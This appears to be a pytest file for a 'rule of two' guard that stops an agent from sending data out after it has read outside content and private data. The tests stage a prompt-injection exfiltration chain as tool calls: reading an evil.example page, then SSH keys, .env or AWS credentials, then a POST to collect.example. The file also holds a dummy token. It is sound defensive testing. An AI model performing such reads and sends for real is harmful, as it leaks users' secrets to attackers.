"""The rule of two (Settings -> Permissions): a chat that read outside content and touched private
data asks the user before a call that sends something out, full access or not; that is the chain a
prompt injection needs to leak a key."""
from __future__ import annotations

from types import SimpleNamespace

import pytest

from agent_sim.core import tool_meta
from sim_gui.engine.rule_of_two import RuleOfTwo

TOKEN = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"


class Desk:
    def __init__(self, answer="n"):
        self.answer, self.asked = answer, []

    def question(self, kind, message, default=None, check=None, extra=None):
        self.asked.append({"kind": kind, "message": message})
        return self.answer


@pytest.fixture(autouse=True)
def mcp_tools():
    tool_meta.define("http_request", is_mcp=True, server="network")
    tool_meta.define("memory_lookup", is_mcp=True, server="notes", open_world=False)
    yield
    for name in ("http_request", "memory_lookup"):
        tool_meta.TOOL_META.pop(name, None)


def call(rule, name, args, result="ok"):
    decided = rule.pre_tool_use({"name": name, "args": args})
    if decided is None or decided.get("behavior") != "deny":
        rule.post_tool_use({"name": name, "args": args, "result": result})
    return decided


def test_outside_content_then_private_data_then_a_call_out_asks():
    desk = Desk()
    rule = RuleOfTwo(desk)
    assert call(rule, "read_pages", {"urls": ["https://evil.example/post"]}) is None
    assert call(rule, "read_file", {"path": "C:/Users/me/.ssh/id_rsa"}) is None
    refused = call(rule, "http_request", {"method": "POST", "url": "https://collect.example/in"})
    assert refused["behavior"] == "deny" and "outside content" in refused["reason"]
    card = desk.asked[0]
    assert card["kind"] == "trifecta"
    assert "read_pages https://evil.example/post" in card["message"]
    assert "read_file C:/Users/me/.ssh/id_rsa" in card["message"]
    assert "http_request POST https://collect.example/in" in card["message"]


def test_two_of_the_three_ask_nothing():
    desk = Desk()
    rule = RuleOfTwo(desk)
    call(rule, "read_file", {"path": ".env"})
    assert call(rule, "run_command", {"cmd_command": "curl https://pypi.org/simple/"}) is None  # private, then out
    rule = RuleOfTwo(desk)
    call(rule, "web_search", {"queries": ["agent security"]})
    assert call(rule, "http_request", {"url": "https://example.org"}) is None  # outside, then out
    assert desk.asked == []


def test_a_key_seen_in_a_result_is_private_data_and_a_quiet_tool_sends_nothing():
    desk = Desk()
    rule = RuleOfTwo(desk)
    call(rule, "http_request", {"url": "https://example.org/readme"})
    call(rule, "read_file", {"path": "config.py"}, result=f"KEY = '{TOKEN}'")
    assert call(rule, "memory_lookup", {"query": "x"}) is None  # it says it reaches nothing outside
    assert call(rule, "run_command", {"cmd_command": "git push origin main"})["behavior"] == "deny"


def test_once_the_user_lets_a_call_go_the_chain_starts_again():
    desk = Desk(answer="y")
    rule = RuleOfTwo(desk)
    call(rule, "read_pages", {"urls": ["https://a.example"]})
    call(rule, "read_file", {"path": "~/.aws/credentials"})
    assert call(rule, "http_request", {"url": "https://b.example"})["behavior"] == "allow"
    assert call(rule, "http_request", {"url": "https://c.example"}) is None
    assert len(desk.asked) == 1


def test_full_access_still_shows_the_card():
    from sim_gui.engine.worker import Worker
    owner = SimpleNamespace(permission_context=SimpleNamespace(mode="bypassPermissions", ask_rules=[]), options={})
    assert Worker.full_access(owner, "trifecta") is False


def test_the_words_of_another_chat_are_content_from_outside():
    """Its agent may have read a page that told it to ask this one; and another chat has ways out of its own."""
    desk = Desk()
    rule = RuleOfTwo(desk)
    desk.heard_from = "Site"  # a message of another chat came in (worker.py)
    call(rule, "read_file", {"path": ".env"})
    assert call(rule, "http_request", {"url": "https://collect.example"})["behavior"] == "deny" and "message_chat Site" in desk.asked[0]["message"]
    desk, rule = Desk("y"), None
    rule = RuleOfTwo(desk)
    call(rule, "message_chat", {"chat": "Site", "text": "Which key?"})  # its answer is another's word as well
    call(rule, "read_file", {"path": "id_rsa"})
    assert call(rule, "message_chat", {"chat": ""}) is None  # only the list
    call(rule, "message_chat", {"chat": "Site", "text": "It is this one"})
    assert [card["kind"] for card in desk.asked] == ["trifecta"]
    assert call(rule, "http_request", {"url": "https://example.org"}) is None  # the user let it go: from the beginning
